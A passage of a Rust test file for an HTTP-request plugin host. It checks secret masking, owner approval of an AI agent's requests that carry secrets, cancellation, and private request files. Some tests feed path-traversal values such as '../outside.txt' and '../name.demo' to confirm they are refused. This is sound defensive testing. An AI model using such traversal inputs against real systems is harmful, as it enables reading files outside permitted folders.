    let titles: Vec<_> = read.marks.iter().map(|m| m.title.as_str()).collect();
    assert_eq!(titles, ["Ping", "Big"]);

    let mut person = Host::person(&sb.state, &plugin, &file, &cancel);
    let mut run = |mark: usize| {
        let input = files::RunInput {
            path: &file,
            text: &text,
            mark: read.marks[mark].line,
            environment: Some("dev"),
        };
        let mut serve = |method: &str, params: Value| person.handle(method, params);
        files::run(&sb.state, &plugin, &input, &cancel, Some(&mut serve)).unwrap()
    };
    let big = run(1);
    assert!(big.title.starts_with("200 OK"), "{}", big.title);
    let mut result = run(0);
    let sent = format!("Bearer {secret}");
    let seen = server.seen.lock().unwrap();
    assert_eq!(seen.last().unwrap().header("authorization"), sent);
    drop(seen);
    let plugins_view = serde_json::to_string(&result).unwrap();
    assert!(!plugins_view.contains(secret), "{plugins_view}");
    assert_eq!(result.parts[0].kind, files::PartKind::Json);
    person.unmask(&mut result);
    let body = result.parts[0].text.as_deref().unwrap();
    let body: Value = serde_json::from_str(body).unwrap();
    assert_eq!(body["auth"], sent);

    let mut ask = never;
    let mut agent = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut ask);
    let answer = call_send(&mut agent, args, &cancel).unwrap();
    assert!(answer.contains("Bearer ⟦API_TOKEN⟧") && !answer.contains(secret));

    let log = plugins::log::read(&sb.state, &plugin.scope, &plugin.manifest.id).unwrap();
    assert!(
        log.contains("mcp call send") && !log.contains(secret),
        "{log}"
    );
}

#[test]
fn cancel_frees_the_http_plugin_while_the_owner_or_the_server_is_silent() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    save(&sb, "dev", &[("API_TOKEN", "e2e-super-secret-token-42")]);
    let hold = Arc::new(Mutex::new(()));
    let gate = hold.clone();
    let held = hold.lock().unwrap();
    let server = Server::start(move |seen| {
        if seen.path() == "/slow" {
            drop(gate.lock());
        }
        reply("200 OK", "", "ok")
    });
    let plugin = http_plugin(&sb);
    let text = |path: &str| format!("GET {}{path}\nA: {{{{API_TOKEN}}}}\n", server.url);
    let args = |path: &str| json!({"text": text(path), "path": repo, "environment": "dev"});

    let cancel = Cancel::default();
    let mut ask = |_: &str, _: &str| {
        cancel.store(true, Ordering::SeqCst);
        Err(Error::Cancelled)
    };
    let mut agent = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut ask);
    let cancelled = call_send(&mut agent, args("/slow"), &cancel);
    assert!(matches!(cancelled, Err(Error::Cancelled)), "{cancelled:?}");
    assert_eq!(server.count(), 0);

    let cancel = Cancel::default();
    thread::scope(|s| {
        let run = s.spawn(|| {
            let mut allow = |_: &str, _: &str| Ok(true);
            let mut agent = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut allow);
            call_send(&mut agent, args("/slow"), &cancel)
        });
        crate::testutil::eventually("the request is sent", || {
            sb.state.plugin_files.is_busy(&plugin)
        });
        // Another file is answered meanwhile.
        let file = repo.join("b.http");
        let calm = Cancel::default();
        let read = files::read(
            &sb.state,
            &plugin,
            (&file, "GET http://a\n"),
            None,
            &calm,
            None,
        )
        .unwrap();
        assert!(read.late);
        cancel.store(true, Ordering::SeqCst);
        let cancelled = run.join().unwrap();
        assert!(matches!(cancelled, Err(Error::Cancelled)), "{cancelled:?}");
    });
    drop(held);

    let calm = Cancel::default();
    let mut ask = never;
    let mut agent = Host::agent(&sb.state, &plugin, &repo, None, &calm, &mut ask);
    let answer = call_send(&mut agent, args("/fast"), &calm).unwrap();
    assert!(answer.contains("200 OK"), "{answer}");
}

#[test]
fn private_files_are_written_and_listed() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let mut host = Host::person(&sb.state, &plugin, &repo, &cancel);
    let write = |name: &str| json!({"name": name, "text": "run ping\n"});
    let written = host
        .handle("host/private/write", write("health.demo"))
        .unwrap();
    let path = Path::new(written["path"].as_str().unwrap());
    assert_eq!(fs::read_to_string(path).unwrap(), "run ping\n");
    for bad in ["bad/name.demo", "../name.demo", "", ".detached-trash"] {
        assert!(host.handle("host/private/write", write(bad)).is_err());
    }
    let listed = host.handle("host/private/list", json!({})).unwrap();
    assert_eq!(
        listed,
        json!({"files": [{"name": "health.demo", "path": path}]})
    );
}

#[test]
fn shared_only_environments_work_without_named_environments() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let file = repo.join("a.http");
    fs::write(
        repo.join("http-client.env.json"),
        r#"{"$shared":{"host":"https://shared.test"}}"#,
    )
    .unwrap();
    fs::write(
        repo.join("http-client.private.env.json"),
        r#"{"$shared":{"TOKEN":"shared-secret-99"}}"#,
    )
    .unwrap();

    assert!(environments(&sb.state, &file).unwrap().is_empty());

    let server = Server::start(|seen| reply("200 OK", "", seen.header("x-token")));
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let mut host = Host::person(&sb.state, &plugin, &file, &cancel);
    let all = host.handle("host/environments", json!({})).unwrap();
    assert_eq!(
        all,
        json!({"environments": [{
            "name": "",
            "values": {"host": "https://shared.test"},
            "secrets": ["TOKEN"],
            "places": {
                "host": "http-client.env.json",
                "TOKEN": "http-client.private.env.json",
            },
        }]})
    );
    let answer = host
        .handle(
            "host/send",
            json!({"method": "GET", "url": server.url, "headers": [["X-Token", "{{TOKEN}}"]]}),
        )
        .unwrap();
    assert_eq!(
        server.seen.lock().unwrap()[0].header("x-token"),
        "shared-secret-99"
    );
    assert_eq!(answer["body"], "⟦TOKEN⟧");

    fs::write(
        repo.join("http-client.env.json"),
        r#"{"dev":{"x":"1"},"$shared":{"host":"https://shared.test"}}"#,
    )
    .unwrap();
    keep_variable(&sb.state, &file, None, ("once", "tmp"), Keep::Once).unwrap();
    let all = host.handle("host/environments", json!({})).unwrap();
    let nameless = &all["environments"][0];
    assert_eq!(nameless["name"], "");
    assert_eq!(nameless["values"]["host"], "https://shared.test");
    assert_eq!(nameless["secrets"], json!(["TOKEN", "once"]));
}

#[test]
fn http_body_file_path_fills_variables_and_refuses_secrets_and_escapes() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    fs::write(sb.path("outside.txt"), "outside").unwrap();
    fs::create_dir_all(repo.join("data")).unwrap();
    fs::write(repo.join("data/body.json"), r#"{"name":"{{file}}"}"#).unwrap();
    fs::write(repo.join("data/{{SECRET}}.json"), "literal").unwrap();
    fs::write(repo.join("data/secret-file-name.json"), "resolved").unwrap();
    fs::write(
        repo.join("http-client.env.json"),
        r#"{"dev":{"file":"body","escape":"../outside.txt"}}"#,
    )
    .unwrap();
    save(&sb, "dev", &[("SECRET", "secret-file-name")]);

    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let plugin = http_plugin(&sb);
    let file = repo.join("a.http");
    let cancel = Cancel::default();
    let text = format!(
        "### Prep\nGET {0}/prep\n\n> {{% client.global.set('dyn', 'body') %}}\n\n\
         ### Send\nPOST {0}/send\n\n< ./data/{{{{file}}}}.json\n\n\
         ### Dyn\nPOST {0}/dyn\n\n< ./data/{{{{dyn}}}}.json\n",
        server.url
    );
    let mut reading = Host::reading(&sb.state, &plugin, &file, &cancel);
    let mut serve = |method: &str, params: Value| reading.handle(method, params);
    let read = files::read(
        &sb.state,
        &plugin,
        (&file, &text),
        Some("dev"),
        &cancel,
        Some(&mut serve),
    )
    .unwrap();
    assert!(read.problems.is_empty(), "{:?}", read.problems);
    assert_eq!(read.cards[2].first, [2]);

    let run = |body: &str, mark: u32| {
        let mut person = Host::person(&sb.state, &plugin, &file, &cancel);
        let input = files::RunInput {
            path: &file,
            text: body,
            mark,
            environment: Some("dev"),
        };
        let mut serve = |method: &str, params: Value| person.handle(method, params);
        files::run(&sb.state, &plugin, &input, &cancel, Some(&mut serve))
    };
    let sent = run(&text, read.marks[1].line).unwrap();
    assert_eq!(sent.state, files::RunState::Good);
    assert_eq!(
        server.seen.lock().unwrap().last().unwrap().body,
        r#"{"name":"body"}"#
    );

    for (req, why) in [
        (
            format!("POST {}/send\n\n< ./data/{{{{SECRET}}}}.json\n", server.url),
            "secret",
        ),
        (
            format!(
                "@p = ./data/{{{{SECRET}}}}.json\nPOST {}/send\n\n< {{{{p}}}}\n",
                server.url
            ),
            "secret",
        ),
        (
            format!("POST {}/send\n\n< {{{{escape}}}}\n", server.url),
            "outside the repository's folder",
        ),
    ] {
        let mark = if req.starts_with('@') { 2 } else { 1 };
        let err = run(&req, mark).unwrap_err().to_string();
        assert!(
            err.to_ascii_lowercase().contains(why) && !err.contains("secret-file-name"),
            "{req}: {err}"
        );
    }
    assert_eq!(server.count(), 1);
}

#[test]
fn plain_http_request_sends_despite_broken_env_file_for_person_only() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    fs::write(repo.join("http-client.env.json"), r#"{"dev":"#).unwrap();
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let plugin = http_plugin(&sb);
    let file = repo.join("a.http");
    let cancel = Cancel::default();
    let run = |text: &str, mark: u32, env: Option<&str>| {
        let mut person = Host::person(&sb.state, &plugin, &file, &cancel);
        let input = files::RunInput {
            path: &file,
            text,
            mark,
            environment: env,
        };
        let mut serve = |method: &str, params: Value| person.handle(method, params);
        files::run(&sb.state, &plugin, &input, &cancel, Some(&mut serve))
    };

    let plain = format!("GET {}/ok\n", server.url);
    let res = run(&plain, 1, None).unwrap();
    assert_eq!(res.state, files::RunState::Good);
    assert!(res.title.starts_with("200 OK"), "{}", res.title);

    let local = format!("@url = {}/local\nGET {{{{url}}}}\n", server.url);
    let res = run(&local, 2, None).unwrap();
    assert_eq!(res.state, files::RunState::Good);
    assert_eq!(server.count(), 2);

    for (text, env) in [
        ("GET http://{{host}}/x\n", None),
        (plain.as_str(), Some("dev")),
    ] {
        let err = run(text, 1, env).unwrap_err().to_string();
        assert!(err.contains("http-client.env.json"), "{text}: {err}");
    }

    let mut ask = never;
    let mut agent = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut ask);
    let refused = call_send(&mut agent, json!({"text": plain, "path": repo}), &cancel).unwrap();
    assert!(refused.contains("http-client.env.json"), "{refused}");

    let err = agent
        .handle("host/send", json!({"method": "GET", "url": server.url}))
        .unwrap_err()
        .to_string();
    assert!(err.contains("http-client.env.json"), "{err}");

    assert_eq!(server.count(), 2);
}

#[test]
fn removing_a_secret_drops_its_allowed_addresses() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let other = sb.clone_pair("web");
    let ws = sb.state.save_workspace("Work".into(), None).unwrap();
    for dir in [&repo, &other] {
        sb.state
            .add_folder(Some(ws.clone()), dir.display().to_string())
            .unwrap();
    }
    save(
        &sb,
        "dev",
        &[("TOKEN", "secret-token-1"), ("OTHER", "secret-other-2")],
    );
    let repo_place = secrets::Place::Repository(ws.clone(), repo.display().to_string());
    secrets::save_in(
        &sb.state,
        &repo_place,
        "own",
        &[("REPO_KEY".into(), "repo-secret-3".into())],
        true,
    )
    .unwrap();
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let as_agent = |dir: &Path, env: &str, secret: &str, allow: Option<bool>| {
        let mut asked = Vec::new();
        let mut ask = |name: &str, to: &str| {
            asked.push(format!("{name} {to}"));
            Ok(allow.expect("owner was asked unexpectedly"))
        };
        let req = json!({
            "environment": env,
            "method": "GET",
            "url": server.url,
            "headers": [["X-Auth", format!("{{{{{secret}}}}}")]],
            "redirects": true,
        });
        let mut host = Host::agent(&sb.state, &plugin, dir, Some(&ws), &cancel, &mut ask);
        let res = host.handle("host/send", req);
        drop(host);
        (res.map_err(|e| e.to_string()), asked)
    };

    for (dir, env, secret) in [
        (&repo, "dev", "TOKEN"),
        (&repo, "dev", "OTHER"),
        (&repo, "own", "REPO_KEY"),
        (&other, "dev", "TOKEN"),
    ] {
        assert_eq!(as_agent(dir, env, secret, Some(true)).1.len(), 1);
        assert!(as_agent(dir, env, secret, None).0.is_ok());
    }

    // Removing one variable drops only that variable's allowed addresses.
    secrets::save_over(
        &sb.state,
        &secrets::Place::Everywhere,
        "dev",
        &[("OTHER".into(), String::new())],
        &["TOKEN".into(), "OTHER".into()],
    )
    .unwrap();
    assert!(as_agent(&repo, "dev", "OTHER", None).0.is_ok());
    save(
        &sb,
        "dev",
        &[("TOKEN", "secret-token-new"), ("OTHER", "secret-other-2")],
    );
    assert_eq!(as_agent(&repo, "dev", "TOKEN", Some(false)).1.len(), 1);
    assert_eq!(as_agent(&other, "dev", "TOKEN", Some(false)).1.len(), 1);

    // Removing a repository environment drops its allowed addresses without touching other profiles.
    secrets::remove(&sb.state, &repo_place, "own").unwrap();
    secrets::save_in(
        &sb.state,
        &repo_place,
        "own",
        &[("REPO_KEY".into(), "repo-secret-new".into())],
        true,
    )
    .unwrap();
    assert_eq!(as_agent(&repo, "own", "REPO_KEY", Some(false)).1.len(), 1);
    assert!(as_agent(&repo, "dev", "OTHER", None).0.is_ok());

    // Removing the whole profile drops the remaining secrets' allowed addresses.
    secrets::remove(&sb.state, &secrets::Place::Everywhere, "dev").unwrap();
    save(&sb, "dev", &[("OTHER", "secret-other-new")]);
    assert_eq!(as_agent(&repo, "dev", "OTHER", Some(false)).1.len(), 1);
}

#[test]
fn a_value_kept_as_a_secret_leaves_the_files_that_are_committed() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let sub = repo.join("a");
    fs::create_dir_all(&sub).unwrap();
    let env = |dir: &Path| dir.join("http-client.env.json");
    let root = "{\n  \"dev\": {\n    \"token\": \"old\",\n    \"host\": 1.10\n  },\n  \"stage\": {\"token\": \"other\"}\n}\n";
    fs::write(env(&repo), root).unwrap();
    fs::write(
        env(&sub),
        "{\"dev\": {\"a\": 1, \"token\": \"old\", \"token\": \"older\"}, \"x\": 1}",
    )
    .unwrap();
    let try_keep = |name: &str| {
        let (file, to) = (sub.join("x.http"), Keep::Secret);
        keep_variable(&sb.state, &file, Some("dev"), (name, "s3cret"), to)
    };
    let keep = |name: &str| try_keep(name).unwrap();
    let text = |dir: &Path| fs::read_to_string(env(dir)).unwrap();
    let store = sb.state.data_dir.join("secrets");
    keep("first");
    fs::write(&store, "broken").unwrap();
    try_keep("token").unwrap_err();
    assert_eq!(text(&repo), root);
    fs::remove_file(&store).unwrap();
    keep("token");
    assert_eq!(text(&repo), root.replace("\"token\": \"old\",\n    ", ""));
    assert_eq!(text(&sub), "{\"dev\": {\"a\": 1}, \"x\": 1}");
    keep("a");
    assert_eq!(text(&sub), "{\"dev\": {}, \"x\": 1}");

    let shared = "{\"$shared\": {\"key\": \"old\"}, \"dev\": {}}";
    fs::write(env(&sub), shared).unwrap();
    let told = try_keep("key").unwrap_err().to_string();
    assert!(
        told.contains("is kept in Detached") && told.contains("$shared"),
        "{told}"
    );
    assert_eq!(text(&sub), shared);
}

#[test]
fn a_private_file_is_used_in_the_checkout_it_was_opened_from() {
    let sb = Sandbox::new();
    let (repo, other) = (sb.clone_pair("api"), sb.clone_pair("web"));
    let tree = sb.path("tree");
    let at = tree.display().to_string();
    sb.git(&repo, &["worktree", "add", "-qb", "side", &at]);
    for (dir, name) in [(&repo, "main"), (&tree, "side"), (&other, "other")] {
        let text = format!("{{\"{name}\": {{}}}}");
        fs::write(dir.join("http-client.env.json"), text).unwrap();
    }
    let private = repo.join(".git/detached/local/private/Requests/p.http");
    fs::create_dir_all(private.parent().unwrap()).unwrap();
    fs::write(&private, "").unwrap();
    assert_eq!(
        crate::api::repo_root(&private),
        crate::os::canonical(&repo).ok()
    );
    let names = |file: &Path, from: Option<&Path>| {
        environments(&sb.state, used_in(&sb.state, file, from)).unwrap()
    };
    assert_eq!(names(&private, None), ["main"]);
    assert_eq!(names(&private, Some(&tree)), ["side"]);
    assert_eq!(names(&private, Some(&other)), ["main"]);
    assert_eq!(names(&repo.join("x.http"), Some(&tree)), ["main"]);
}

#[test]
fn private_files_follow_the_requested_repository() {
    let sb = Sandbox::new();
    let api = sb.clone_pair("api");
    let web = sb.clone_pair("web");
    let outside = sb.clone_pair("outside");
    let ws = sb.state.save_workspace("ws".into(), None).unwrap();
    let folders: Vec<_> = [&api, &web]
        .into_iter()
        .map(|p| p.to_string_lossy().into_owned())
        .collect();
    sb.state
        .update(|s| {
            let own = s.workspaces.iter_mut().find(|w| w.id == ws).unwrap();
            own.folders.extend(folders);
            Ok(())
        })
        .unwrap();

    let server = Server::start(|seen| reply("200 OK", "", seen.path().as_bytes()));
    let api_private = RepoStore::open(&sb.state, &api)
        .unwrap()
        .write_private(
            &sb.state,
            "Requests",
            "api-only.http",
            &format!("GET {}/api\n", server.url),
        )
        .unwrap();
    let web_private = RepoStore::open(&sb.state, &web)
        .unwrap()
        .write_private(
            &sb.state,
            "Requests",
            "web-only.http",
            &format!("GET {}/web\n", server.url),
        )
        .unwrap();
    let web_public = web.join("public.http");
    fs::write(&web_public, format!("GET {}/public\n", server.url)).unwrap();

    let plugin = http_plugin(&sb);
    let cancel = Cancel::default();
    let mut ask = never;
    let mut host = Host::agent(&sb.state, &plugin, &api, Some(&ws), &cancel, &mut ask);
    assert_eq!(
        host.handle("host/private/list", json!({})).unwrap(),
        json!({"files": [{"name": "api-only.http", "path": api_private}]})
    );
    assert_eq!(
        host.handle("host/private/list", json!({"path": &web}))
            .unwrap(),
        json!({"files": [{"name": "web-only.http", "path": web_private}]})
    );
    assert_eq!(
        host.handle("host/private/list", json!({"path": &web_public}))
            .unwrap(),
        json!({"files": [{"name": "web-only.http", "path": web_private}]})
    );
    assert!(
        host.handle("host/private/list", json!({"path": &outside}))
            .is_err()
    );
    assert!(
        host.handle(
            "host/private/write",
            json!({"name": "bad.http", "text": "GET a.test\n", "path": &outside})
        )
        .is_err()
    );

    let call = |tool: &str, args: Value| -> Result<String> {
        let mut ask = never;
        let mut agent = Host::agent(&sb.state, &plugin, &api, Some(&ws), &cancel, &mut ask);
        let mut serve = |method: &str, params: Value| agent.handle(method, params);
        mcp::call_tool_with_host(&sb.state, &plugin, tool, args, &cancel, Some(&mut serve))
            .map(|out| out.to_string())
    };
    let listed = call("requests", json!({"path": &web})).unwrap();
    assert!(
        listed.contains("public.http") && listed.contains("web-only.http"),
        "{listed}"
    );
    assert!(!listed.contains("api-only.http"), "{listed}");

    let saved = call(
        "save",
        json!({
            "name": "saved-web",
            "text": format!("GET {}/saved\n", server.url),
            "path": &web,
        }),
    )
    .unwrap();
    assert!(saved.contains("saved-web.http"), "{saved}");
    assert!(
        RepoStore::open(&sb.state, &web)
            .unwrap()
            .list_private("Requests")
            .unwrap()
            .iter()
            .any(|f| f.name == "saved-web.http")
    );
    assert!(
        RepoStore::open(&sb.state, &api)
            .unwrap()
            .list_private("Requests")
            .unwrap()
            .iter()
            .all(|f| f.name != "saved-web.http")
    );

    let sent = call("send", json!({"file": "saved-web", "path": &web})).unwrap();
    assert!(sent.contains("200 OK") && sent.contains("/saved"), "{sent}");

    let original = format!("GET {}/saved\n", server.url);
    let updated = format!("GET {}/replaced\n", server.url);
    let save_json =
        |args: Value| -> Value { serde_json::from_str(&call("save", args).unwrap()).unwrap() };
    let refused = save_json(json!({"name": "saved-web", "text": &updated, "path": &web}));
    assert_eq!(refused["isError"], true, "{refused}");
    let text = refused["content"][0]["text"].as_str().unwrap();
    assert!(
        text.contains("saved-web.http") && text.contains("replace: true"),
        "{text}"
    );
    let same = save_json(json!({"name": "saved-web", "text": &original, "path": &web}));
    assert_eq!(same["isError"], false, "{same}");
    let replaced =
        save_json(json!({"name": "saved-web", "text": &updated, "path": &web, "replace": true}));
    assert_eq!(replaced["isError"], false, "{replaced}");
    let store = RepoStore::open(&sb.state, &web).unwrap();
    let saved_file = store
        .list_private("Requests")
        .unwrap()
        .into_iter()
        .find(|f| f.name == "saved-web.http")
        .unwrap();
    assert_eq!(fs::read_to_string(&saved_file.path).unwrap(), updated);
    let trashed: Vec<_> = fs::read_dir(store.local.join("trash"))
        .unwrap()
        .map(|e| fs::read_to_string(e.unwrap().path().join("saved-web.http")).unwrap())
        .collect();
    assert_eq!(trashed, [original]);
}
